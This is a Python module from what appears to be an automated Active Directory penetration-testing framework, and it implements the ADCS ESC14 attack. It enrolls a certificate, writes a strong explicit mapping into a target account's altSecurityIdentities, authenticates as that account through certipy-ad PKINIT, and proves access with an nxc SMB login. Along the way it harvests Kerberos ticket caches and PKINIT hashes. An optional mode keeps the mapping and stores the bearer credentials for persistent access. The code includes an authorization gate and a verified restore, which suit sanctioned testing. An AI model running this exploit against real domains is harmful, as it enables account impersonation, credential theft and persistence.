"""ESC14 Scenario A: strong explicit certificate mapping with verified restore.

The operator's current identity enrolls a certificate, then temporarily maps
that certificate to an account whose altSecurityIdentities attribute is writable.
Only a target-bound ticket login proves the identity handoff. Existing target
mappings are preserved and restored after the proof. Unexpected concurrent
changes halt the restore so they cannot be silently overwritten.
"""

from __future__ import annotations

import json
import re
import tempfile
from collections import Counter
from pathlib import Path

from cryptography import x509
from cryptography.hazmat.primitives.serialization.pkcs12 import load_key_and_certificates
from cryptography.x509.oid import ExtendedKeyUsageOID, ObjectIdentifier

from .. import netresolve, proof, states
from ..recommend import ParamSpec, values
from ._credential_common import _SnapshotPath
from ._reveal_common import pkinit_hashes
from .adcs_esc1 import _RE_AUTH_OK, _RE_CCACHE, _RE_REQ_ISSUED
from .base import CAP_CCACHE, CAP_PFX, Credential, SecretReveal, StepRecord, ValidationExecutor, redact_argv
from .forge_common import _shred


_CACHE_LOGIN = re.compile(r"\[\+\]\s+(\S+)\s+from ccache(?:\s|$)", re.I)
_AUTH_ERROR_CODE = re.compile(r"\b(KDC_ERR_[A-Z_]+|STATUS_[A-Z_]+)\b", re.I)
_SMARTCARD_LOGON = ObjectIdentifier("1.3.6.1.4.1.311.20.2.2")
_MAX_PFX_BYTES = 10 * 1024 * 1024


def _account(principal: str) -> str:
    return (principal or "").rsplit("\\", 1)[-1].split("@", 1)[0]


def _mapping_from_pfx(path: Path) -> str | None:
    """Accept only a client-auth certificate usable for strong SKI mapping."""
    if not path.is_file() or path.is_symlink() or not 0 < path.stat().st_size <= _MAX_PFX_BYTES:
        return None
    try:
        key, cert, _ = load_key_and_certificates(path.read_bytes(), None)
        if key is None or cert is None:
            return None
        ski = cert.extensions.get_extension_for_class(x509.SubjectKeyIdentifier).value.digest
        eku = cert.extensions.get_extension_for_class(x509.ExtendedKeyUsage).value
        if not (ExtendedKeyUsageOID.CLIENT_AUTH in eku or _SMARTCARD_LOGON in eku):
            return None
        try:
            san = cert.extensions.get_extension_for_class(x509.SubjectAlternativeName).value
            if any(isinstance(value, x509.OtherName) for value in san):
                return None
        except x509.ExtensionNotFound:
            pass
        return "X509:<SKI>" + ski.hex()
    except (ValueError, TypeError, x509.ExtensionNotFound):
        return None


class ADCSESC14Executor(ValidationExecutor):
    technique = "ADCS-ESC14"
    technique_class = "adcs"
    terminal_kind = "cert_issued_and_used"
    recovers_credentials = True
    mutating = True
    retention_supported = True
    verified_recipe = True  # owned-lab CLI proof: ESC14 ticket -> target login -> DCSYNC
    pre = frozenset({states.S0_USER_CREDS})
    eff = frozenset({states.S_LOOTED_CREDS})
    recipe_ref = (
        "certipy-ad req as current identity -> strong X509 SKI mapping on target "
        "-> certipy-ad auth as target -> exact cache login -> restore mapping"
    )

    def param_specs(self, ctx, finding):
        e = finding.entity or {}
        return [
            ParamSpec(
                "ca_host",
                "target_host",
                "Issuing CA host.",
                e.get("ca_host") or finding.host or None,
                "Explicit CA endpoint.",
            ),
            ParamSpec("ca", "free", "Issuing CA name.", e.get("ca"), "No implicit CA selector."),
            ParamSpec(
                "template",
                "free",
                "Client-auth template for the current identity.",
                e.get("template"),
                "Must issue a certificate without a UPN otherName SAN.",
            ),
            ParamSpec(
                "target_account",
                "escalation_target",
                "Account whose altSecurityIdentities attribute is writable.",
                e.get("target_account"),
                "Explicit mapping target.",
            ),
            ParamSpec(
                "reauth_target",
                "target_host",
                "SMB host for target-ticket proof.",
                e.get("reauth_target") or ctx.config.dc_ip,
                "A separate cache-backed login establishes the target identity.",
            ),
        ]

    def target_identity(self, ctx, finding, params):
        v = values(params)
        return {
            **ctx.config.resolve_target_identity(v["ca_host"]),
            "principal": v["target_account"],
            "domain": ctx.config.domain,
        }

    def steps_preview(self, ctx, finding, params):
        v = values(params)
        return [
            f"read and preserve altSecurityIdentities on {v['target_account']}",
            f"certipy-ad req -ca {v['ca']} -template {v['template']} -target {v['ca_host']}",
            "parse private certificate; require client-auth EKU, SKI, no UPN SAN",
            "temporarily set strong X509:<SKI> mapping; read back",
            f"certipy-ad auth -username {v['target_account']} followed by cache-backed SMB on {v['reauth_target']}",
            (
                "keep the proved mapping and privately store certificate/ticket material"
                if ctx.config.retain_access
                else "restore prior mappings and destroy issued bearer files; read back exact baseline"
            ),
        ]

    @staticmethod
    def _auth(ctx):
        cfg, caps = ctx.config, ctx.input_caps or {}
        principal = caps.get("principal") or cfg.username or ""
        user = _account(principal)
        if not user:
            return None
        if caps.get("nt_hash"):
            return user, ["-hashes", caps["nt_hash"]], ["-p", caps["nt_hash"]]
        if caps.get("password"):
            return user, ["-p", caps["password"]], ["-p", caps["password"]]
        if cfg.nt_hash:
            return user, ["-hashes", cfg.nt_hash], ["-p", cfg.nt_hash]
        if cfg.password:
            return user, ["-p", cfg.password], ["-p", cfg.password]
        return None

    def _read(self, ctx, target, auth, steps, label):
        user, _, bloody_auth = auth
        argv = [
            "bloodyAD",
            "-d",
            ctx.config.domain,
            "-u",
            user,
            *bloody_auth,
            "-H",
            ctx.config.dc_ip,
            "-i",
            ctx.config.dc_ip,
            "--json",
            "get",
            "object",
            "--attr",
            "altSecurityIdentities",
            target,
        ]
        res = ctx.runner.run(argv, timeout=ctx.config.tool_timeout_s)
        mappings = None
        if res.returncode == 0 and not res.error and not res.timed_out:
            try:
                parsed = json.loads(res.stdout or "")
                if isinstance(parsed, list) and len(parsed) == 1 and isinstance(parsed[0], dict):
                    record = parsed[0]
                    values = record.get("altSecurityIdentities", [])
                    if (
                        isinstance(record.get("distinguishedName"), str)
                        and record["distinguishedName"]
                        and isinstance(values, list)
                        and all(isinstance(value, str) and value for value in values)
                    ):
                        mappings = values
            except (ValueError, TypeError):
                pass
        ok = mappings is not None
        steps.append(StepRecord(label, ok, redact_argv(argv), res.returncode))
        return mappings

    def _set(self, ctx, target, mappings, auth, steps, label):
        user, _, bloody_auth = auth
        argv = [
            "bloodyAD",
            "-d",
            ctx.config.domain,
            "-u",
            user,
            *bloody_auth,
            "-H",
            ctx.config.dc_ip,
            "-i",
            ctx.config.dc_ip,
            "set",
            "object",
            target,
            "altSecurityIdentities",
        ]
        for mapping in mappings:
            argv += ["-v", mapping]
        res = ctx.runner.run(argv, timeout=ctx.config.tool_timeout_s)
        ok = res.returncode == 0 and not res.error and not res.timed_out
        steps.append(
            StepRecord(
                label,
                ok,
                redact_argv(
                    ["<mapping>" if i and argv[i - 1] == "-v" else arg for i, arg in enumerate(argv)]
                ),
                res.returncode,
            )
        )
        return ok

    def teardown(self, ctx, obligation, steps=None):
        steps = [] if steps is None else steps
        target, mapping = obligation["target"], obligation.get("mapping")
        baseline = obligation["baseline"]
        auth = self._auth(ctx)
        restored = False
        folder = Path(obligation["folder"])
        try:
            if auth is not None:
                current = self._read(ctx, target, auth, steps, "read_esc14_before_restore")
                if current is not None and Counter(current) == Counter(baseline):
                    restored = True
                elif mapping and current is not None and Counter(current) == Counter(
                    [*baseline, mapping]
                ):
                    wrote = self._set(
                        ctx, target, baseline, auth, steps, "restore_esc14_baseline"
                    )
                    after = self._read(ctx, target, auth, steps, "verify_esc14_baseline")
                    restored = wrote and after is not None and Counter(after) == Counter(baseline)
        finally:
            _shred(folder)
        gone = all(not path.is_file() for path in folder.glob("*.pfx")) and all(
            not path.is_file() for path in folder.glob("*.ccache")
        )
        return {
            "performed": True,
            "verified": restored and gone,
            "method": "restore exact prior mappings, read back, destroy issued PFX/cache",
        }

    def revealed_secrets(self, artifact):
        return list(artifact.get("_reveal", []))

    def _retain_credentials(self, ctx, target, pfx_bytes, ccache_bytes):
        """Persist both bearer forms before declaring the mapping retained."""
        from ..credential_store import CredentialStore

        if not pfx_bytes or not ccache_bytes:
            raise ValueError("missing ESC14 bearer material")
        principal = f"{_account(target)}@{ctx.config.domain}"
        credentials = [
            Credential(
                state=states.cred_for(principal),
                channel=channel,
                value=_SnapshotPath(data, kind),
                principal=principal,
                domain=ctx.config.domain,
                source_technique=self.technique,
                secret_type=kind,
                auth_usable=kind == "ccache",
            )
            for kind, channel, data in (
                ("pfx", CAP_PFX, pfx_bytes),
                ("ccache", CAP_CCACHE, ccache_bytes),
            )
        ]
        CredentialStore.from_config(ctx.config).upsert(credentials)

    def execute(self, ctx, finding, params):
        cfg, v = ctx.config, values(params)
        target = v["target_account"]
        steps, errors = [], []
        gate = {"classifier": "not_required", "op": None}
        mutation = {
            "applied": False,
            "rollback": {"performed": False, "verified": False, "method": None},
        }
        artifact = {
            "_reveal": [],
            "steps": [],
            "gate": gate,
            "mutation": mutation,
            "terminal_fact": None,
            "complete": False,
            "errors": errors,
        }
        ctx._pending_reveal_artifact = artifact

        def finish():
            artifact["steps"] = [step.as_step() for step in steps]
            return artifact

        auth = self._auth(ctx)
        if auth is None:
            errors.append("missing_enrollment_auth")
            return finish()
        if cfg.retain_access and ctx.composed:
            errors.append("retention_unsupported_in_composed_chain")
            return finish()
        baseline = self._read(ctx, target, auth, steps, "baseline_esc14_mapping")
        if baseline is None:
            errors.append("target_mapping_unreadable")
            return finish()
        verdict = ctx.authorizer.authorize(
            "esc14_explicit_mapping", {"target_account": target, "ca_host": v["ca_host"]}
        )
        if verdict == "denied":
            gate.update(classifier="denied", op="esc14_explicit_mapping")
            errors.append("gate_denied:esc14_explicit_mapping")
            return finish()
        if verdict == "approved":
            gate.update(classifier="approved", op="esc14_explicit_mapping")

        Path(ctx.output_dir).mkdir(parents=True, exist_ok=True)
        with tempfile.TemporaryDirectory(prefix=".esc14-", dir=ctx.output_dir) as scratch:
            folder = Path(scratch)
            pfx = folder / "enrolled.pfx"
            user, certipy_auth, _ = auth
            argv = [
                "certipy-ad",
                "req",
                "-u",
                f"{user}@{cfg.domain}",
                *certipy_auth,
                "-dc-ip",
                cfg.dc_ip,
                "-ca",
                v["ca"],
                "-template",
                v["template"],
                "-target",
                v["ca_host"],
                "-out",
                pfx.name,
            ]
            obligation = {
                "target": target,
                "baseline": baseline,
                "mapping": None,
                "folder": scratch,
            }
            ctx._pending_teardown = obligation
            mapped = authenticated = reauthed = False
            try:
                res = ctx.runner.run(
                    argv, timeout=cfg.tool_timeout_s, cwd=scratch, env={"KRB5CCNAME": None}
                )
                issued = (
                    res.returncode == 0
                    and not res.error
                    and not res.timed_out
                    and bool(_RE_REQ_ISSUED.search((res.stdout or "") + (res.stderr or "")))
                    and pfx.is_file()
                )
                mapping = _mapping_from_pfx(pfx) if issued else None
                steps.append(
                    StepRecord(
                        "enroll_esc14_certificate", bool(mapping), redact_argv(argv), res.returncode
                    )
                )
                if not mapping:
                    errors.append("strong_mapping_certificate_unavailable")
                elif mapping in baseline:
                    errors.append("esc14_mapping_already_present")
                else:
                    obligation["mapping"] = mapping
                    mutation["applied"] = True  # certificate issuance remains in the CA DB
                    before = self._read(ctx, target, auth, steps, "recheck_esc14_baseline")
                    if before is None or Counter(before) != Counter(baseline):
                        errors.append("esc14_baseline_changed")
                    else:
                        wrote = self._set(
                            ctx, target, [*baseline, mapping], auth, steps, "add_esc14_mapping"
                        )
                        current = self._read(
                            ctx, target, auth, steps, "verify_esc14_mapping_added"
                        )
                        mapped = (
                            wrote
                            and current is not None
                            and Counter(current) == Counter([*baseline, mapping])
                        )
                    if not mapped:
                        errors.append("esc14_mapping_unconfirmed")
                    else:
                        auth_argv = [
                            "certipy-ad",
                            "auth",
                            "-pfx",
                            str(pfx),
                            "-username",
                            _account(target),
                            "-domain",
                            cfg.domain,
                            "-dc-ip",
                            cfg.dc_ip,
                        ]
                        res = ctx.runner.run(
                            auth_argv,
                            timeout=cfg.tool_timeout_s,
                            cwd=scratch,
                            env={"KRB5CCNAME": None},
                            # Certipy prompts when the enrolled identity and the
                            # explicitly mapped target differ. The operator chose
                            # that target in the preview; answer its two possible
                            # username/domain mismatch prompts non-interactively.
                            input_data="Y\nY\n",
                        )
                        output = (res.stdout or "") + (res.stderr or "")
                        match = _RE_CCACHE.search(output)
                        cache = folder / Path(match[1]).name if match else None
                        authenticated = (
                            res.returncode == 0
                            and bool(_RE_AUTH_OK.search(output))
                            and cache is not None
                            and cache.is_file()
                            and _account(target).casefold() in output.casefold()
                        )
                        steps.append(
                            StepRecord(
                                "pkinit_as_mapped_target",
                                authenticated,
                                redact_argv(auth_argv),
                                res.returncode,
                            )
                        )
                        if not authenticated:
                            errors.append("esc14_pkinit_failed")
                            predicates = (
                                res.returncode == 0,
                                bool(_RE_AUTH_OK.search(output)),
                                match is not None,
                                bool(cache and cache.is_file()),
                                _account(target).casefold() in output.casefold(),
                            )
                            errors.append(
                                "esc14_pkinit_predicates:"
                                + "".join("1" if flag else "0" for flag in predicates)
                            )
                            code = _AUTH_ERROR_CODE.search(output)
                            if code:
                                errors.append("esc14_pkinit_code:" + code[1].upper())
                        else:
                            access_argv = [
                                "nxc",
                                "smb",
                                v["reauth_target"],
                                "--use-kcache",
                                *netresolve.nxc_kerberos_flags(cfg),
                            ]
                            res = ctx.runner.run(
                                access_argv,
                                timeout=cfg.tool_timeout_s,
                                cwd=scratch,
                                env={"KRB5CCNAME": str(cache)},
                            )
                            identities = [
                                _account(m[1]).casefold()
                                for m in _CACHE_LOGIN.finditer(res.stdout or "")
                            ]
                            reauthed = (
                                res.returncode == 0 and _account(target).casefold() in identities
                            )
                            steps.append(
                                StepRecord(
                                    "target_ticket_login",
                                    reauthed,
                                    redact_argv(access_argv),
                                    res.returncode,
                                )
                            )
                            if not reauthed:
                                errors.append("esc14_target_login_failed")
                            else:
                                artifact["_reveal"].extend(
                                    pkinit_hashes(self.technique, target, output)
                                )
                                artifact["_ccache_bytes"] = cache.read_bytes()
                                if cfg.retain_access:
                                    artifact["_pfx_bytes"] = pfx.read_bytes()
            finally:
                retained = False
                if cfg.retain_access and mapped and authenticated and reauthed:
                    try:
                        pfx_bytes = artifact.pop("_pfx_bytes")
                        cache_bytes = artifact["_ccache_bytes"]
                        _shred(folder)
                        if any(path.is_file() for path in folder.glob("*.pfx")) or any(
                            path.is_file() for path in folder.glob("*.ccache")
                        ):
                            raise OSError("temporary bearer material remains")
                        self._retain_credentials(ctx, target, pfx_bytes, cache_bytes)
                    except (KeyError, OSError, ValueError, TypeError):
                        errors.append("retention_persistence_failed")
                    else:
                        retained = True
                        mutation["retained"] = True
                        mutation["rollback"] = {
                            "performed": False,
                            "verified": False,
                            "method": "proved mapping intentionally retained",
                        }
                if not retained:
                    mutation["rollback"] = self.teardown(ctx, obligation, steps)
                if retained or mutation["rollback"]["verified"]:
                    ctx._pending_teardown = None
                else:
                    errors.append("esc14_restore_unverified")

        complete = bool(
            mapped and authenticated and reauthed
            and (
                mutation.get("retained")
                or (mutation["rollback"]["verified"] and not cfg.retain_access)
            )
        )
        if not complete:
            artifact.pop("_ccache_bytes", None)
        artifact["terminal_fact"] = proof.build_terminal_fact(
            self.terminal_kind,
            ok=complete,
            impersonated=f"{_account(target)}@{cfg.domain}",
            predicate=(
                "issued a certificate, installed a strong explicit mapping, "
                "authenticated as the mapped account, and "
                + ("retained the mapping by operator choice" if mutation.get("retained")
                   else "restored the mapping")
            )
            if complete
            else "ESC14 explicit mapping authentication was not proved clean",
            proof_token=proof.proof_token(
                self.technique,
                cfg.domain,
                target,
                v["ca"],
                "mapped_auth" if complete else "unconfirmed",
            ),
            extra={
                "ca": v["ca"],
                "template": v["template"],
                "target_account": target,
                "ca_host": v["ca_host"],
            },
        )
        artifact["complete"] = complete
        return finish()

    def produced(self, ctx, finding, params, artifact):
        recovered = super().produced(ctx, finding, params, artifact)
        if recovered:
            return recovered
        if not artifact.get("complete"):
            return []
        data = artifact.get("_ccache_bytes")
        if not data:
            return []
        if "_ccache_snapshot" not in artifact:
            artifact["_ccache_snapshot"] = _SnapshotPath(data, "ccache")
        target = values(params)["target_account"]
        principal = f"{_account(target)}@{ctx.config.domain}"
        return [
            Credential(
                state=states.cred_for(principal),
                channel=CAP_CCACHE,
                value=artifact["_ccache_snapshot"],
                principal=principal,
                domain=ctx.config.domain,
                source_technique=self.technique,
                secret_type="ccache",
            )
        ]
